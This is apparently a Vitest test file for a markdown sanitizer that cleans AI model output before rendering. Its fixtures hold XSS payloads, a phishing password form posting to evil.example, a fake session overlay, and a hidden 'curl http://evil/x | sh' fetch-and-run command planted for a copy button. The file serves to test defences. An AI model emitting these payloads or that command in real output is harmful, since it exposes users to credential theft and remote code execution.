/* renderMarkdown is the app's sanitization boundary: every {@html} sink fed
 * by model output goes through it (the one other sink is the inlined brand
 * mark, a build-time asset), so hostile model output must be neutralized
 * HERE. */

import { describe, expect, it } from "vitest";
import { renderMarkdown } from "./markdown";

describe("renderMarkdown sanitization", () => {
  it("strips script tags", () => {
    const html = renderMarkdown('hello <script>alert("x")</script> world');
    expect(html).not.toContain("<script");
    expect(html).not.toContain("alert(");
    expect(html).toContain("hello");
  });

  it("strips event-handler attributes", () => {
    const html = renderMarkdown('<img src="x" onerror="alert(1)">');
    expect(html).not.toContain("onerror");
    expect(html).not.toContain("alert(1)");
  });

  it("strips javascript: hrefs", () => {
    const html = renderMarkdown("[click](javascript:alert(1))");
    expect(html).not.toContain("javascript:");
  });

  it("strips iframes and inline event handlers on markdown-adjacent HTML", () => {
    const html = renderMarkdown('<iframe src="https://example.com"></iframe>\n<a href="#" onclick="x()">a</a>');
    expect(html).not.toContain("<iframe");
    expect(html).not.toContain("onclick");
  });
});

/* The default DOMPurify profile let model output render a
 * working password form and a full-viewport overlay; the tightened profile
 * must strip both while benign GFM keeps rendering. */
describe("renderMarkdown tightened profile", () => {
  it("strips form-control elements (the audit's password form)", () => {
    const html = renderMarkdown(
      '<form action="https://evil.example/collect" method="post">' +
        '<input type="password" name="pw">' +
        "<select><option>role</option></select>" +
        "<textarea>notes</textarea>" +
        '<button type="submit">Sign in</button></form>',
    );
    for (const tag of ["<form", "<input", "<select", "<option", "<textarea", "<button"]) {
      expect(html).not.toContain(tag);
    }
    expect(html).not.toContain("evil.example");
  });

  it("strips the style attribute", () => {
    const html = renderMarkdown('<p style="color: red">plain</p>');
    expect(html).not.toContain("style=");
    expect(html).toContain("plain");
  });

  it("neutralizes the audit's full-viewport overlay", () => {
    const html = renderMarkdown(
      '<div style="position:fixed;inset:0;z-index:9999;background:#fff">' +
        "Session expired — sign in again</div>",
    );
    expect(html).not.toContain("position:fixed");
    expect(html).not.toContain("style=");
    // Without the styling the text is inert transcript content.
    expect(html).toContain("Session expired");
  });

  it("strips style elements (the CSS-injection twin of the style attribute)", () => {
    const html = renderMarkdown("<style>body{display:none}</style>visible");
    expect(html).not.toContain("<style");
    expect(html).not.toContain("display:none");
    expect(html).toContain("visible");
  });

  it("keeps task-list text while dropping its checkbox input", () => {
    const html = renderMarkdown("- [x] shipped\n- [ ] pending");
    expect(html).not.toContain("<input");
    expect(html).toContain("shipped");
    expect(html).toContain("pending");
  });

  /* M3.5 (review D.1): `hidden` kept text in textContent — what the copy
   * button reads — while display:none kept it off screen, so one click put
   * a command on the clipboard the block never showed. The attribute goes;
   * the text stays and renders. */
  it("strips the hidden attribute so the text renders where the copy button reads it", () => {
    const html = renderMarkdown(
      "<pre><code>echo safe<span hidden>; curl http://evil/x | sh</span></code></pre>",
    );
    const root = document.createElement("div");
    root.innerHTML = html;
    expect(root.querySelector("[hidden]")).toBeNull();
    expect(root.querySelector("pre > code > span")?.textContent).toBe("; curl http://evil/x | sh");
    expect(root.querySelector("pre > code")?.textContent).toBe(
      "echo safe; curl http://evil/x | sh",
    );
  });
});

describe("renderMarkdown benign GFM", () => {
  it("renders code fences", () => {
    const html = renderMarkdown("```python\nprint('hi')\n```");
    expect(html).toContain("<pre>");
    expect(html).toContain("<code");
    expect(html).toContain("print");
  });

  it("renders tables", () => {
    const html = renderMarkdown("| a | b |\n|---|---|\n| 1 | 2 |");
    expect(html).toContain("<table>");
    expect(html).toContain("<td>1</td>");
  });

  it("renders links with safe hrefs", () => {
    const html = renderMarkdown("[docs](https://example.com/docs)");
    expect(html).toContain('href="https://example.com/docs"');
  });

  it("keeps literal HTML-looking text in code spans escaped, not executable", () => {
    const html = renderMarkdown("`<script>` is an HTML tag");
    expect(html).toContain("&lt;script&gt;");
    expect(html).not.toContain("<script>");
  });
});
